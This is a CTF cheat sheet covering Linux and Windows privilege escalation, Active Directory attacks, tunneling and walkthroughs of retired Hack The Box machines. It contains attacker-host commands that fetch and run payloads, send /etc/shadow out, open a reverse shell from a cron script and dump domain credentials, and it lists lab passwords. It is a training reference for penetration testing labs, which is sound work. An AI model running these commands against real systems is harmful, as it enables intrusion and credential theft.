# HTB CTF Comprehensive Skill Reference

> Consolidated reference covering enumeration, exploitation, privilege escalation,
> Active Directory attacks, tool usage, tunneling, file transfer, and machine walkthroughs.
> Based on IppSec methodology and HTB machine patterns.

---

## Table of Contents

1. [Methodology & Checklists](#methodology--checklists)
2. [File Transfer](#file-transfer)
3. [Tunneling & Pivoting](#tunneling--pivoting)
4. [Tool Usage](#tool-usage)
5. [Linux Privilege Escalation](#linux-privilege-escalation)
6. [Windows Privilege Escalation](#windows-privilege-escalation)
7. [Active Directory Attacks](#active-directory-attacks)
8. [Machine Walkthroughs](#machine-walkthroughs)

---

## Methodology & Checklists

### Linux Privesc Checklist

Run-through-in-order. Stop when you find something that escalates.

#### Phase 1 — Current User (60 seconds)

```bash
id; hostname; uname -a; cat /etc/os-release
sudo -l                 # single highest-leverage check
groups
```

- `sudo -l` checked? GTFOBins for any allowed binary.
- `groups` includes `docker`, `lxd`, `disk`, `sudo`, `wheel`, `adm`?

#### Phase 2 — Historical Commands

```bash
cat ~/.bash_history ~/.zsh_history ~/.mysql_history ~/.psql_history 2>/dev/null
```

#### Phase 3 — SUID / SGID / Capabilities

```bash
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

- Each SUID binary checked against GTFOBins?
- Custom SUIDs in `/opt`, `/usr/local/bin` inspected?

#### Phase 4 — Scheduled Tasks

```bash
ls -la /etc/cron.{d,daily,hourly,weekly,monthly}
cat /etc/crontab
systemctl list-timers --all
./pspy64 -pf -i 1000 | tee pspy.log   # run for 5+ minutes
grep 'UID=0' pspy.log
```

- All scripts referenced from cron checked for write permission?
- All directories containing those scripts checked for write permission?

#### Phase 5 — File Mining

```bash
find / -iname "*.conf" -o -iname "*.config" -o -iname "*.ini" 2>/dev/null | grep -vE "^/(usr|var|proc|sys)"
find / -iname "*.bak" -o -iname "*.old" -o -iname "*.swp" -o -iname "*.kdbx" 2>/dev/null
grep -RinE "(pass|pwd|secret|key|token)\s*[:=]" /etc /opt /home /var/www 2>/dev/null
```

#### Phase 6 — SSH Keys

```bash
find / -name "id_rsa*" -o -name "authorized_keys" 2>/dev/null
ls -la /home/*/.ssh/ /root/.ssh/ 2>/dev/null
```

#### Phase 7 — Services / Sockets

```bash
ss -tlnp; ss -ulnp
ps -ef | grep -v "\[" | sort -u
```

- Listening on `127.0.0.1` services identified? Tunnel them back.

#### Phase 8 — Writable PATH / World-Writable

```bash
echo $PATH | tr ':' '\n' | xargs -I{} ls -la {} 2>/dev/null | grep "^d.*w.*"
find / -path /proc -prune -o -type f \( -perm -o+w -o -perm -g+w \) -print 2>/dev/null | grep -vE "^/(sys|proc|run|dev|tmp)"
```

#### Phase 9 — Kernel / Sudo / Docker / LXD

```bash
uname -a; sudo -V
./linux-exploit-suggester.sh
id | grep -E "docker|lxd"
# docker group → docker run -v /:/mnt --rm -it alpine chroot /mnt
```

#### Phase 10 — NFS

```bash
cat /etc/exports    # look for no_root_squash
showmount -e <ip>
```

#### Phase 11 — Automated

```bash
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

---

### Windows Privesc Checklist

Run-through-in-order. Stop when you find something that escalates.

#### Phase 1 — Current User (60 seconds)

```powershell
whoami /all
whoami /priv
whoami /groups
systeminfo
```

- `SeImpersonate` / `SeAssignPrimaryToken` Enabled? → Potato attack
- `SeBackup` / `SeRestore` / `SeTakeOwnership`? → file-based privesc
- `SeDebug`? → process injection

#### Phase 2 — Credentials in Default Places

```powershell
# PowerShell history
Get-Content $env:USERPROFILE\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
# Autologon
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Default* 2>$null
# Cached creds
cmdkey /list
# Sysprep / Unattend
Get-Content C:\Windows\Panther\Unattend.xml -ErrorAction SilentlyContinue
# IIS web.config
Select-String -Path C:\inetpub\wwwroot\*\web.config -Pattern "password|connectionString" 2>$null
```

#### Phase 3 — Scheduled Tasks / Services

```powershell
schtasks /query /fo LIST /v | findstr /i "TaskName Run As Action"
Get-WmiObject win32_service -Filter "startmode='auto'" | Select Name, PathName, StartName
# Unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows" | findstr /i /v """
```

#### Phase 4 — Installed Software

```powershell
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select DisplayName, DisplayVersion
```

- Check each for known privesc CVEs (Jenkins, MSSQL, Tomcat, etc.)

#### Phase 5 — Registry Secrets

```powershell
# AlwaysInstallElevated (both must be 1 → MSI to SYSTEM)
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer 2>$null
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer 2>$null
# PuTTY / WinSCP / VNC saved sessions
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s 2>$null
```

#### Phase 6 — Local Admin Password Reuse

```powershell
reg save HKLM\SAM C:\Windows\Temp\sam.save
reg save HKLM\SYSTEM C:\Windows\Temp\system.save
# Offline: impacket-secretsdump LOCAL -system system.save -sam sam.save
```

#### Phase 7 — Network Position

```powershell
ipconfig /all; arp -a; route print
Get-NetTCPConnection -State Listen | Select LocalAddress, LocalPort
```

#### Phase 8 — Token Impersonation

```powershell
whoami /priv | findstr /i Impersonate
# Win 7-10 (≤1803) / 2008-2016 → JuicyPotato
# Win 10 (1809+) / 2019 → PrintSpoofer / RoguePotato
# Modern → GodPotato (broadest coverage)
```

#### Phase 9 — Kernel / Patches

```bash
# Off-host with systeminfo.txt
wes.py sysinfo.txt -i 'Elevation of Privilege' -c | head -20
```

#### Phase 10 — Automated

```powershell
.\winPEASany.exe quiet > peas.txt
```

#### Phase 11 — Domain Context

If domain-joined → run BloodHound, pivot to AD attack chain.

---

### Active Directory Chain Checklist

#### Phase 0 — Confirm AD

- nmap shows ports 88 + 389 (+ 445 + 636 + 3268)
- `/etc/hosts` updated with DC FQDN
- Realm captured (e.g. `htb.local`)

#### Phase 1 — Anonymous Enumeration

```bash
rpcclient -U "" -N <ip>    # enumdomusers, querydispinfo, getdompwinfo
ldapsearch -x -H ldap://<ip> -b "DC=x,DC=local" "(objectClass=user)" sAMAccountName description '*' '+'
smbmap -H <ip>
smbclient -L //<ip>/ -N
kerbrute userenum --dc <ip> -d <DOMAIN> users.txt
```

#### Phase 2 — Userlist + Password Policy

- Save userlist to `users.txt`
- Grep all `description` fields for cleartext passwords
- Inspect custom attributes (e.g., `cascadeLegacyPwd`)

#### Phase 3 — AS-REPRoasting

```bash
impacket-GetNPUsers <dom>/ -usersfile users.txt -no-pass -dc-ip <ip> -format hashcat -outputfile asrep.hashes
hashcat -m 18200 asrep.hashes rockyou.txt -r best64.rule
```

#### Phase 4 — GPP cpassword (Anonymous SMB)

```bash
# Download SYSVOL/Replication share recursively
smbclient //<ip>/Replication -N -c 'recurse ON; prompt OFF; mget *'
find . -iname "Groups.xml"
gpp-decrypt '<cpassword>'
```

#### Phase 5 — Password Spraying

```bash
# Check lockout policy first
kerbrute passwordspray --dc <ip> -d <DOMAIN> users.txt 'Welcome1!'
crackmapexec smb <ip> -u users.txt -p 'Welcome1!' --continue-on-success
```

#### Phase 6 — Authenticated Enumeration (BloodHound)

```bash
bloodhound-python -u <u> -p '<p>' -d <dom> -ns <ip> -c All
# Import → Mark owned → "Find Shortest Paths to Domain Admins"
# Also: "Find Principals with DCSync Rights"
```

#### Phase 7 — Kerberoasting

```bash
impacket-GetUserSPNs <dom>/<u>:<p> -dc-ip <ip> -request -outputfile kerberoast.hashes
hashcat -m 13100 kerberoast.hashes rockyou.txt -r best64.rule
```

#### Phase 8 — ACL Exploitation

| Edge | Abuse |
|---|---|
| `WriteDACL` on domain | Grant DCSync rights |
| `WriteOwner` | Take ownership → WriteDACL |
| `GenericAll` on user | Reset password |
| `GenericAll` on group | Add member |
| `GenericWrite` on user | Add SPN → targeted Kerberoast |
| `ForceChangePassword` | Reset password |

#### Phase 9 — DCSync

```bash
impacket-secretsdump <dom>/<u>:<p>@<dc> -just-dc
```

#### Phase 10 — Pass-the-Hash / Pass-the-Ticket

```bash
evil-winrm -i <dc> -u Administrator -H <NTLM>
impacket-psexec -hashes :<NTLM> Administrator@<dc>
```

#### Phase 11 — Golden Ticket (engagement only)

```bash
impacket-ticketer -nthash <krbtgt> -domain-sid <SID> -domain <dom> Administrator
KRB5CCNAME=Administrator.ccache impacket-psexec -k -no-pass Administrator@<dc>
```

---

## File Transfer

### Attacker-Side Servers

```bash
sudo python3 -m http.server 80                    # HTTP
sudo impacket-smbserver share . -smb2support      # SMB
python3 -m pyftpdlib -p 21 -d .                   # FTP
nc -lvnp 4444 > received.bin                      # Netcat receive
```

### Linux Target Download

```bash
wget http://<atk>/file -O /tmp/file
curl -O http://<atk>/file
# No wget/curl:
exec 3<>/dev/tcp/<atk>/80; echo -e "GET /file HTTP/1.0\r\n\r\n" >&3; cat <&3 > /tmp/file
python3 -c "import urllib.request; urllib.request.urlretrieve('http://<atk>/file','/tmp/file')"
# Fileless exec:
curl -s http://<atk>/x.sh | bash
```

### Windows Target Download

```powershell
# PowerShell
iwr http://<atk>/file -OutFile $env:TEMP\file -UseBasicParsing
(New-Object Net.WebClient).DownloadFile("http://<atk>/file","C:\Windows\Temp\file")
# certutil
certutil.exe -urlcache -f http://<atk>/file C:\Windows\Temp\file
# SMB
copy \\<atk>\share\file C:\Windows\Temp\file
# In-memory (no disk artefact)
IEX (New-Object Net.WebClient).DownloadString('http://<atk>/p.ps1')
```

### Upload / Exfil

```bash
# Linux
curl -X PUT --upload-file /etc/shadow http://<atk>/up
cat /etc/shadow | nc <atk> 4444
```

```powershell
# Windows
(New-Object Net.WebClient).UploadFile('http://<atk>:8000/up','PUT','C:\Windows\Temp\file')
copy C:\Windows\Temp\file \\<atk>\share\
```

### Common Mistakes

| Mistake | Fix |
|---|---|
| Server on wrong interface | Bind to `tun0` IP |
| Forgetting `chmod +x` | `chmod +x` after download |
| AV deletes during download | Use in-memory exec (IEX) |
| Forgetting `-UseBasicParsing` on Server Core | Add the flag |

---

## Tunneling & Pivoting

### When To Tunnel

- Internal service binds to `127.0.0.1`
- Need to scan/attack host B reachable only from compromised host A
- Need a SOCKS proxy for all tools to traverse the foothold

### chisel — Fastest, Simplest

```bash
# Attacker
./chisel server -p 8000 --reverse

# Victim
./chisel client <atk>:8000 R:1080:socks
# → SOCKS5 proxy on attacker's 127.0.0.1:1080

# Specific port forward
./chisel client <atk>:8000 R:8080:127.0.0.1:80

# Use via proxychains
echo "socks5 127.0.0.1 1080" >> /etc/proxychains.conf
proxychains nmap -sT -Pn -n --top-ports 50 10.10.20.0/24
proxychains evil-winrm -i 10.10.20.5 -u user -p pass
```

### SSH Tunneling

```bash
# Local port forward (remote service → attacker)
ssh -L 8080:127.0.0.1:80 user@<victim>

# Remote port forward (attacker service → victim)
ssh -R 4444:127.0.0.1:4444 user@<victim>

# Dynamic SOCKS
ssh -D 1080 user@<victim>
ssh -fN -D 1080 user@<victim>    # background, no shell
```

### socat — When SSH Unavailable

```bash
socat TCP-LISTEN:8080,reuseaddr,fork TCP:internal:8080
```

### ligolo-ng — Modern Alternative

```bash
# Attacker
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert

# Victim
./agent -connect <atk>:11601 -ignore-cert
```

### SSHuttle — Quick Pseudo-VPN

```bash
sshuttle -r user@<victim> 10.10.20.0/24
```

### Port Forwarding Decision Matrix

| Need | Tool | Command |
|---|---|---|
| Generic pivot, all protocols | chisel SOCKS | `chisel client X R:1080:socks` |
| One internal port | SSH `-L` | `ssh -L localport:127.0.0.1:remoteport user@host` |
| Receive callback through firewall | SSH `-R` | `ssh -R 4444:127.0.0.1:4444 user@host` |
| L3 routing (modern) | ligolo-ng | see above |
| One-shot port relay | socat | see above |

### Common Mistakes

| Mistake | Fix |
|---|---|
| SOCKS configured but proxychains uses `socks4` | Use `socks5` |
| nmap over proxychains is slow | Use `-sT -Pn -n` and small port lists |
| ICMP/UDP through SOCKS | SOCKS is TCP-only; use ligolo for L3 |

---

## Tool Usage

### Gobuster

```bash
# Directory/file fuzz
gobuster dir -u http://<ip>/ -w <wordlist> -x php,html,txt -t 50 -o out.txt
# Vhost discovery
gobuster vhost -u http://<ip>/ -w subdomains-top1million-20000.txt
# DNS subdomain brute
gobuster dns -d <domain> -w subdomains-top1million-20000.txt -t 50
```

**Useful flags:** `-x` extensions, `-t 50` threads, `-k` ignore TLS, `-c <cookie>` auth, `-r` follow redirects

**Recommended wordlists:**
- `raft-medium-words.txt` (default)
- `directory-list-2.3-medium.txt` (DirBuster classic)
- `quickhits.txt` (appliances)

### Hashcat

**Common modes:**

| Mode | Hash | Source |
|---|---|---|
| 0 | MD5 | weak creds |
| 100 | SHA1 | legacy apps |
| 1000 | NTLM | Windows hashes |
| 5600 | NetNTLMv2 | Responder |
| 13100 | Kerberoast TGS | service tickets |
| 18200 | AS-REP roast | pre-auth disabled |
| 1800 | sha512crypt $6$ | /etc/shadow |
| 3200 | bcrypt | htpasswd |
| 13400 | KeePass | KDBX databases |
| 22921 | OpenSSH key | ssh2john output |

**Standard recipe:**
```bash
hashcat -m <mode> hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
# If fails: try d3ad0ne.rule or OneRuleToRuleThemAll.rule
# If still fails: mask attack
hashcat -m <mode> hashes.txt -a 3 ?u?l?l?l?l?l?l?d
```

**Decision:** `hashid <hash>` → mode → rockyou+best64 → bigger rules → mask → give up, try pass-the-hash

### Impacket Toolkit

**Universal auth syntax:**
```
<domain>/<user>:<password>@<target>
<domain>/<user>@<target> -hashes <LM>:<NTLM>
<domain>/<user>@<target> -k -no-pass    # Kerberos via KRB5CCNAME
```

**Key scripts:**

| Script | Purpose | Example |
|---|---|---|
| `secretsdump` | DCSync / SAM dump | `impacket-secretsdump <dom>/<u>:<p>@<dc> -just-dc` |
| `GetNPUsers` | AS-REP roasting | `impacket-GetNPUsers <dom>/ -usersfile users.txt -no-pass -format hashcat` |
| `GetUserSPNs` | Kerberoasting | `impacket-GetUserSPNs <dom>/<u>:<p> -dc-ip <ip> -request` |
| `psexec` | RCE via SMB (SYSTEM) | `impacket-psexec -hashes :<NTLM> Administrator@<ip>` |
| `wmiexec` | Quieter RCE via WMI | `impacket-wmiexec <dom>/<u>:<p>@<ip>` |
| `smbclient` | SMB client (hash support) | `impacket-smbclient <dom>/<u>:<p>@<ip>` |
| `getTGT` | Get Kerberos TGT | `impacket-getTGT <dom>/<u>:<p>` |
| `ticketer` | Golden/Silver tickets | `impacket-ticketer -nthash <krbtgt> -domain-sid <SID> -domain <dom> Administrator` |
| `lookupsid` | SID brute over IPC$ | `impacket-lookupsid '<dom>/'@<ip>` |
| `smbserver` | Serve files via SMB | `sudo impacket-smbserver share . -smb2support` |
| `mssqlclient` | MSSQL client | `impacket-mssqlclient <dom>/<u>:<p>@<ip>` then `enable_xp_cmdshell` |
| `dacledit` | LDAP ACL editor | `impacket-dacledit -action write -rights DCSync -principal '<u>' ...` |
| `addcomputer` | Add machine account | `impacket-addcomputer -computer-name 'fake$' -computer-pass 'Pass!' ...` |
| `ntlmrelayx` | NTLM relay | `sudo impacket-ntlmrelayx -t smb://<victim> -smb2support` |

**Common pitfalls:** `KRB_AP_ERR_SKEW` → `sudo ntpdate <dc-ip>`, wrong realm casing, missing `<DOMAIN>/` prefix.

### CrackMapExec (CME) / NetExec

```bash
# Validate creds + check local admin
crackmapexec smb <ip> -u <u> -p '<p>'    # (Pwn3d!) = local admin

# Spray creds across range
crackmapexec smb 10.10.10.0/24 -u <u> -p '<p>' --continue-on-success

# Enumerate shares / users / groups
crackmapexec smb <ip> -u <u> -p '<p>' --shares
crackmapexec smb <ip> -u <u> -p '<p>' --users
crackmapexec smb <ip> -u <u> -p '<p>' --rid-brute 5000

# Execute commands
crackmapexec smb <ip> -u <u> -p '<p>' -x 'whoami'
crackmapexec smb <ip> -u <u> -p '<p>' --exec-method wmiexec -x 'whoami'

# LDAP enumeration
crackmapexec ldap <ip> -u <u> -p '<p>' --asreproast asrep.hashes
crackmapexec ldap <ip> -u <u> -p '<p>' --kerberoasting kerberoast.hashes

# WinRM check
crackmapexec winrm <ip> -u <u> -p '<p>'

# Pass-the-hash
crackmapexec smb <ip> -u <u> -H <NTLM> --local-auth

# Modules
crackmapexec smb <ip> -u <u> -p '<p>' -M gpp_password
crackmapexec smb <ip> -u <u> -p '<p>' -M lsassy
```

**Key flags:** `--continue-on-success`, `--local-auth`, `-d <DOMAIN>`

### Evil-WinRM

```bash
# Password auth
evil-winrm -i <ip> -u <user> -p '<pass>'
# Pass-the-hash
evil-winrm -i <ip> -u <user> -H <NTLM>
# Kerberos
export KRB5CCNAME=user.ccache
evil-winrm -i <hostname> -r <REALM> -k
```

**In-shell commands:** `download`, `upload`, `Bypass-4MSI`, `menu`, `services`

### Kerbrute

```bash
# Username enumeration (does NOT lock accounts)
./kerbrute userenum --dc <dc-ip> -d <DOMAIN> users.txt
# Password spray
./kerbrute passwordspray --dc <dc-ip> -d <DOMAIN> users.txt 'Welcome1!'
# Bruteforce one user
./kerbrute bruteuser --dc <dc-ip> -d <DOMAIN> passwords.txt <user>
```

### pspy — Linux Process Snooping

```bash
./pspy64 -pf -i 1000 | tee pspy.log
# Look for: CMD: UID=0 PID=... /path/to/script
# UID=0 running a script on schedule = cron privesc candidate
```

- Run for at least 5 minutes (full cron cycle)
- `-f` for filesystem events, `-p` for PIDs

### WinPEAS

```powershell
.\winPEASany.exe quiet > peas.txt
```

**Highest-signal output:**
- `[+]` red = high-confidence privesc
- `Default*Password` = Winlogon autologon
- `AlwaysInstallElevated == 1` = MSI privesc
- Unquoted service path
- `SeImpersonatePrivilege Enabled` = Potato candidate
- Modifiable service binary/config

---

## Linux Privilege Escalation

### sudo + GTFOBins

The single highest-yield Linux privesc check. Always run `sudo -l` first.

**Common escapes:**

| Binary | Escape |
|---|---|
| `vim`/`vi` | `sudo vim -c ':!sh'` |
| `nano` | `^R^X reset; bash 1>&0 2>&0` |
| `less`/`more`/`man` | `!sh` |
| `find` | `sudo find . -exec /bin/sh \; -quit` |
| `awk` | `sudo awk 'BEGIN {system("/bin/sh")}'` |
| `python`/`python3` | `sudo python -c 'import os; os.system("/bin/sh")'` |
| `perl` | `sudo perl -e 'exec "/bin/sh"'` |
| `tar` | `sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` |
| `git` | `sudo git -p help config` then `!sh` |
| `tee` | Append to `/etc/sudoers` |
| `apt` | `sudo apt update -o APT::Update::Pre-Invoke::='/bin/sh'` |

**Decision logic:**
```
sudo -l
 ├─ (ALL:ALL) ALL → sudo bash → root
 ├─ (root) NOPASSWD: /usr/bin/<binary> → check GTFOBins
 ├─ (<user>) NOPASSWD: ALL → sudo -u <user> bash → pivot, re-run sudo -l
 └─ password required → check sudo -V for CVE candidates
```

### Cron Writable Script Abuse

```bash
# 1. Find cron-invoked scripts
cat /etc/crontab; ls -la /etc/cron.*
./pspy64 -pf -i 1000    # wait 5 min, look for UID=0

# 2. Check writability
ls -la /path/to/cron-script.sh

# 3. Drop payload (SUID bash — most reliable)
echo 'cp /bin/bash /tmp/.r; chmod +s /tmp/.r' >> /path/to/cron-script.sh
# Wait one cycle, then:
/tmp/.r -p    # root shell

# Alternative: reverse shell payload
echo 'bash -i >& /dev/tcp/<atk>/4445 0>&1' >> /path/to/cron-script.sh
```

### Credential Reuse

For every credential captured, test against:
1. Every local account on this host (`su - <user>`)
2. Every service on this host (SSH, MySQL, Postgres)
3. Every other host in scope (`crackmapexec smb <range> -u <u> -p '<p>'`)
4. Common mutations (add `!`, `1`, `123`, year)

```bash
# Mass test
crackmapexec smb 10.10.10.0/24 -u <u> -p '<p>' --continue-on-success
crackmapexec smb 10.10.10.0/24 -u <u> -H <NTLM> --local-auth
```

---

## Windows Privilege Escalation

### Token Impersonation (Potato Attacks)

**When:** `whoami /priv` shows `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege`
(typical for IIS, MSSQL, Jenkins service accounts)

**Choose the right Potato:**

| Variant | OS Range |
|---|---|
| JuicyPotato | Win 7-10 (≤1809) / 2008-2016 |
| PrintSpoofer | Win 10 / 2019 |
| RoguePotato | Win 10 (1809+) / 2019 |
| GodPotato | Win 8.1+ / 2012R2+ (broadest) |

```powershell
# PrintSpoofer (modern)
.\PrintSpoofer.exe -i -c cmd

# GodPotato (broadest)
.\GodPotato.exe -cmd "cmd /c whoami"

# JuicyPotato (older)
.\JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c whoami > C:\Windows\Temp\who.txt" -t *
```

### Kernel Exploits

**When:** No token privesc, no credential/service/config privesc found. Older Windows.

```bash
# Capture systeminfo, analyze off-host
wes.py systeminfo.txt -i 'Elevation of Privilege' -c | head -20
```

**Common exploits by era:**

| Exploit | Affected |
|---|---|
| MS16-032 | Win 7/8.1/10, 2008/2012 — PowerShell PoC, very reliable |
| MS15-051 | Win 7-8, 2008-2012 |
| MS10-059 "Chimichurri" | Win 7-2008 |
| PrintNightmare CVE-2021-1675 | Win 10/2019 |

```powershell
# MS16-032 (PowerShell)
IEX (New-Object Net.WebClient).DownloadString('http://atk/Invoke-MS16-032.ps1')
Invoke-MS16-032 -Command 'IEX(...reverse shell...)'
```

### Winlogon Autologon Credential

**When:** Any Windows shell, especially service-purpose boxes.

```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | findstr /i "default autoadmin"
# Look for non-empty DefaultPassword
```

If found: use the cred for WinRM, SMB, BloodHound, DCSync if the account has rights.

**HTB Example:** Sauna — autologon → `svc_loanmgr` → DCSync.

### NTFS Alternate Data Streams (ADS)

**When:** Post-exploitation, can't find root.txt or flag file appears empty.

```cmd
dir /R C:\Users\Administrator\Desktop
:: Shows hidden streams like hm.txt:root.txt:$DATA

more < C:\Users\Administrator\Desktop\hm.txt:root.txt
```

```powershell
Get-Item -Path <file> -Stream *
Get-Content -Path <file> -Stream <name>
```

**HTB Example:** Jeeves — `hm.txt:root.txt` ADS on Administrator desktop.

---

## Active Directory Attacks

### AD Recycle Bin Enumeration

**When:** Authenticated AD access + membership in `AD Recycle Bin` group.

```powershell
# Windows
Get-ADObject -SearchBase "CN=Deleted Objects,DC=cascade,DC=local" `
  -ldapFilter "(objectClass=user)" -IncludeDeletedObjects -Properties *
```

```bash
# Linux
ldapsearch -x -H ldap://<ip> -D '<dom>\<user>' -w '<pass>' \
  -b "CN=Deleted Objects,DC=cascade,DC=local" \
  -E '!1.2.840.113556.1.4.417' '(objectClass=user)' '*' '+'
```

- Tombstoned objects retain all attributes including custom password fields
- Look for password reuse between deleted and current accounts

**HTB Example:** Cascade — deleted `TempAdmin` has `cascadeLegacyPwd` → Administrator password reuse.

### Key AD Attack Patterns

| Attack | Trigger | Tool |
|---|---|---|
| AS-REPRoast | User has `DONT_REQUIRE_PREAUTH` | `impacket-GetNPUsers` |
| Kerberoast | User has SPN registered | `impacket-GetUserSPNs` |
| GPP cpassword | `Groups.xml` in SYSVOL/Replication | `gpp-decrypt` |
| WriteDACL abuse | BloodHound shows WriteDACL edge | PowerView / `impacket-dacledit` |
| DCSync | User has Replicating Directory Changes | `impacket-secretsdump` |
| Pass-the-Hash | Have NTLM hash | `evil-winrm -H` / `impacket-psexec -hashes` |

---

## Machine Walkthroughs

### Active (Windows DC, Easy)

**Chain:** Anonymous SMB → `Replication` share → `Groups.xml` → `gpp-decrypt` → `SVC_TGS:GPPstillStandingStrong2k18` → Kerberoast Administrator → `Ticketmaster1968` → psexec SYSTEM

**Key lessons:**
- Anonymous SMB shares leaking GPO content is a vulnerability class
- `cpassword` AES key is publicly known — always decryptable
- Kerberoast the entire SPN list including privileged users

```
nmap → AD
  └─ smbmap → Replication readable
       └─ Groups.xml → gpp-decrypt → SVC_TGS cred
            └─ GetUserSPNs → Administrator hash
                 └─ hashcat -m 13100 → Ticketmaster1968
                      └─ psexec → SYSTEM
```

### Bashed (Linux, Easy)

**Chain:** Gobuster → `/dev/phpbash.php` webshell → reverse shell as www-data → `sudo -l` → become `scriptmanager` → writable cron script `/scripts/test.py` runs as root → overwrite → root

**Key lessons:**
- Read the website — it telegraphs the attack surface
- `sudo -l` first, every shell, every user
- Writable file executed by another user = Linux privesc archetype

```
nmap → port 80
  └─ gobuster → /dev/phpbash.php → www-data
       └─ sudo -u scriptmanager bash
            └─ pspy → root runs /scripts/test.py
                 └─ overwrite → root
```

### Cascade (Windows DC, Medium)

**Chain:** Anonymous LDAP → `r.thompson` custom attribute `cascadeLegacyPwd` (base64) → SMB shares → `.NET binary + SQLite DB` → reverse engineer AES key → decrypt `arksvc` password → AD Recycle Bin → deleted `TempAdmin` password → Administrator (reuse)

**Key lessons:**
- Custom AD attributes are extremely high-signal
- .NET reversing: decrypt, don't crack (deterministic AES with hardcoded key)
- AD Recycle Bin retains full attribute set of deleted users

```
ldapsearch → cascadeLegacyPwd → r.thompson
  └─ SMB → CascAudit.exe + Audit.db
       └─ dnSpy → AES key → decrypt arksvc password
            └─ AD Recycle Bin → TempAdmin → Administrator
```

### Forest (Windows DC, Easy)

**Chain:** RPC null session → enumerate users → AS-REPRoast `svc-alfresco` → `s3rvice` → WinRM → BloodHound → WriteDACL chain (Account Operators → Exchange Windows Permissions → WriteDACL on domain) → grant DCSync → secretsdump → Administrator NTLM → PtH

**Key lessons:**
- User list is the foothold — AS-REPRoast the whole list
- Exchange-related groups carry surprising permissions
- `WriteDACL on domain` ⇒ DCSync is a one-step jump
- Group nesting invisible from `whoami /groups` — BloodHound essential

```
rpcclient null → users.txt
  └─ AS-REPRoast → svc-alfresco:s3rvice
       └─ evil-winrm → BloodHound
            └─ WriteDACL chain → grant DCSync
                 └─ secretsdump → Administrator NTLM → root
```

### Jeeves (Windows, Medium)

**Chain:** Port 50000 Jenkins unauthenticated → `/script` Groovy console → PowerShell reverse shell as `kohsuke` (SeImpersonate) → Path A: Potato → SYSTEM | Path B: Find `CEH.kdbx` → `keepass2john` → hashcat -m 13400 → `moonshine1` → NTLM hash inside → `impacket-psexec -hashes` → Administrator → `dir /R` → ADS `hm.txt:root.txt`

**Key lessons:**
- Jenkins `/script` endpoint = RCE if unauthenticated
- `SeImpersonate` → Potato (immediate escalation)
- KeePass entries can store NTLM hashes — pass-the-hash, don't crack
- `dir /R` mandatory on Windows post-exploit for ADS

```
nmap → 50000 Jenkins
  └─ /script Groovy → reverse shell (kohsuke, SeImpersonate)
       ├─ Path A: RottenPotato/JuicyPotato → SYSTEM
       └─ Path B: CEH.kdbx → crack → NTLM hash → psexec
            └─ dir /R → hm.txt:root.txt ADS
```

### OpenAdmin (Linux, Easy)

**Chain:** Gobuster → `/ona/` OpenNetAdmin 18.1.1 → CVE-2019-17642 RCE (base64 encode payload) → www-data → DB password `n1nj4WarR10R!` reused for `jimmy` → internal service `127.0.0.1:52846` → crack SHA1 → get Joanna's SSH key → `ssh2john` + `john` → SSH as joanna → `sudo /bin/nano /opt/priv` → nano escape → root

**Key lessons:**
- URL encoding fights: default to base64-on-cmd
- Credentials in app config files reused for system accounts ~50% of the time
- After user pivot, `ss -tlnp` again — new user may see different things
- `sudo nano` is GTFOBins-trivial (`^R^X reset; bash 1>&0 2>&0`)

```
gobuster → /ona/ → ONA 18.1.1 RCE → www-data
  └─ DB password reuse → jimmy
       └─ ss -tlnp → 127.0.0.1:52846 → Joanna's SSH key
            └─ ssh2john → crack → SSH joanna
                 └─ sudo nano → escape → root
```

### Optimum (Windows, Easy)

**Chain:** Port 80 HFS 2.3 → CVE-2014-6287 unauth RCE (`%00{.exec|cmd.}`) → shell as `kostas` → no SeImpersonate → `wes.py` → MS16-032 kernel exploit → SYSTEM

**Key lessons:**
- Banner-driven CVEs are lowest-friction foothold class
- Read exploits before running (null-byte + `.}` closing mandatory)
- Service vs user account distinction: no SeImpersonate → kernel path
- `wes.py` against `systeminfo.txt` = 30-second kernel privesc answer

```
nmap → HFS 2.3
  └─ CVE-2014-6287 → kostas (no SeImpersonate)
       └─ wes.py → MS16-032 → SYSTEM
```

### Sauna (Windows DC, Easy)

**Chain:** Website "Our Team" page → username permutations → Kerbrute validates `fsmith` → AS-REPRoast → `Thestrokes23` → WinRM → WinPEAS finds Winlogon autologon `svc_loanmgr:Moneymakestheworldgoround!` → BloodHound confirms DCSync rights → secretsdump → Administrator NTLM → PtH

**Key lessons:**
- Public websites are the username source on locked-down AD boxes
- Kerberos pre-auth is a boolean oracle for username existence
- `Winlogon\DefaultPassword` is a real-world common misconfig
- WinPEAS + BloodHound complement each other

```
website → names → username-anarchy → kerbrute → fsmith
  └─ AS-REPRoast → Thestrokes23 → evil-winrm
       └─ WinPEAS → autologon svc_loanmgr
            └─ BloodHound → DCSync rights
                 └─ secretsdump → Administrator → root
```

### Sense (FreeBSD/pfSense, Easy)

**Chain:** HTTPS pfSense → gobuster finds `/system-users.txt` + `/changelog.txt` → `rohit:pfsense` default creds → login → CVE-2014-4688 authenticated RCE → root on FreeBSD

**Key lessons:**
- Never brute force a banned service (pfSense: 15 attempts → 24h ban)
- Default credentials are highest-ROI foothold check
- Disclosed files (`changelog`, `users`, `notes`) are the foothold class for appliance boxes
- Banner version + searchsploit = single-shot foothold

```
nmap → 443 pfSense
  └─ gobuster → /system-users.txt → rohit:pfsense
       └─ login → searchsploit pfsense 2.1.3
            └─ CVE-2014-4688 auth RCE → root
```

---

## Quick Reference: Universal Pivots When Stuck

